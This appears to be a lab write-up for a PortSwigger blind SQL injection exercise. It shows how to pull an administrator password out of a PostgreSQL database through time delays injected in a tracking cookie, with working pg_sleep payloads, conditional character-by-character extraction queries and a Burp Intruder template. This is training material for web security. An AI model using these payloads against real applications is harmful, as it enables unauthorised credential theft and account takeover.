## Lab Goal

Exploit a **Blind SQL Injection vulnerability** in the `TrackingId` cookie to extract the administrator password and log in as:

```
administrator
```

---

# Vulnerability

The application uses a tracking cookie for analytics:

```http
Cookie: TrackingId=xxxxx
```

The cookie value is directly inserted into a SQL query.

The application does not display:

- SQL errors
- Query results
- Database output

Therefore, the only way to extract information is by using **time delays**.

---

# Detection

Injection point:

```
TrackingId Cookie
```

Test payload:

```sql
'||pg_sleep(5)--
```

Result:

```
Response delayed by 5 seconds
```

This confirms:

- SQL Injection exists.
- The backend database executes injected SQL.
- Database type is PostgreSQL.

---

# Identifying Database Type

Different DBMSs use different delay functions:

## PostgreSQL

```sql
pg_sleep()
```

## MySQL

```sql
SLEEP()
```

## SQL Server

```sql
WAITFOR DELAY
```

## Oracle

```sql
DBMS_PIPE.RECEIVE_MESSAGE()
```

The successful payload:

```sql
'||pg_sleep(5)--
```

confirmed:

```
Database = PostgreSQL
```

---

# Confirm Administrator Exists

Before extracting the password, verify that the target user exists.

Payload:

```sql
'||(
SELECT CASE 
WHEN EXISTS(
    SELECT 1 
    FROM users 
    WHERE username='administrator'
)
THEN pg_sleep(10)
ELSE pg_sleep(0)
END
)--
```

Result:

```
10 seconds delay
```

Meaning:

```
administrator exists
```

---

# Find Password Length

Use conditional time delay to test password length.

Payload:

```sql
'||(
SELECT CASE
WHEN (
    LENGTH(
        (SELECT password 
         FROM users 
         WHERE username='administrator')
    )=20
)
THEN pg_sleep(10)
ELSE pg_sleep(0)
END
)--
```

Result:

```
10 seconds delay
```

Therefore:

```
Password length = 20 characters
```

---

# Extract Password Characters

Because the application does not return data, extract the password character by character.

PostgreSQL function used:

```sql
SUBSTRING()
```

Example:

Checking the 20th character:

```sql
'||(
SELECT CASE
WHEN (
SUBSTRING(
    (SELECT password 
     FROM users 
     WHERE username='administrator'),
    20,
    1
)='j'
)
THEN pg_sleep(10)
ELSE pg_sleep(0)
END
)--
```

If response is delayed:

```
10 seconds
```

then:

```
20th character = j
```

---

# Burp Intruder Automation

Instead of testing characters manually, use Burp Intruder.

## Attack Type

```
Cluster Bomb
```

---

## Payload Position

Character index:

```
1
2
3
...
20
```

---

## Payload Character List

Example:

```
a-z
0-9
```

---

## Payload Template

```sql
'||(
SELECT CASE
WHEN (
SUBSTRING(
    (SELECT password 
     FROM users 
     WHERE username='administrator'),
    §1§,
    1
)='§a§'
)
THEN pg_sleep(10)
ELSE pg_sleep(0)
END
)--
```

---

## Result Analysis

Normal request:

```
Fast response
```

Wrong character:

```
No delay
```

Correct character:

```
~10 seconds delay
```

Collect all delayed responses to reconstruct the password.

---

# Final Workflow

```
Find SQL Injection
        |
        v
Identify DBMS
        |
        v
Use PostgreSQL pg_sleep()
        |
        v
Confirm administrator exists
        |
        v
Determine password length
        |
        v
Extract password character by character
        |
        v
Login as administrator
```

---

# PostgreSQL Blind SQL Injection Cheat Sheet

## Delay

```sql
pg_sleep(10)
```

---

## Current Database

```sql
current_database()
```

---

## Current User

```sql
current_user
```

---

## Length

```sql
LENGTH()
```

---

## Extract Character

```sql
SUBSTRING(value,position,length)
```

Example:

```sql
SUBSTRING(password,1,1)
```

---

# Bug Bounty Notes

Time-Based Blind SQL Injection is useful when:

- No database errors are shown.
- Query output is hidden.
- Responses are identical.
- Only timing differences are observable.

Common injection points:

```
Cookies

HTTP Headers

GET parameters

POST parameters

JSON bodies

API requests
```

---

# Important Lessons

- A successful `pg_sleep()` confirms SQL execution.
- Blind SQL Injection requires extracting data indirectly.
- Conditional statements convert database values into timing differences.
- Password extraction is automated using Burp Intruder.
- Always identify the DBMS because delay functions differ between databases.

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Time-Based Blind SQL Injection + Data Retrieval

**Database:** PostgreSQL

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with time delays and information retrieval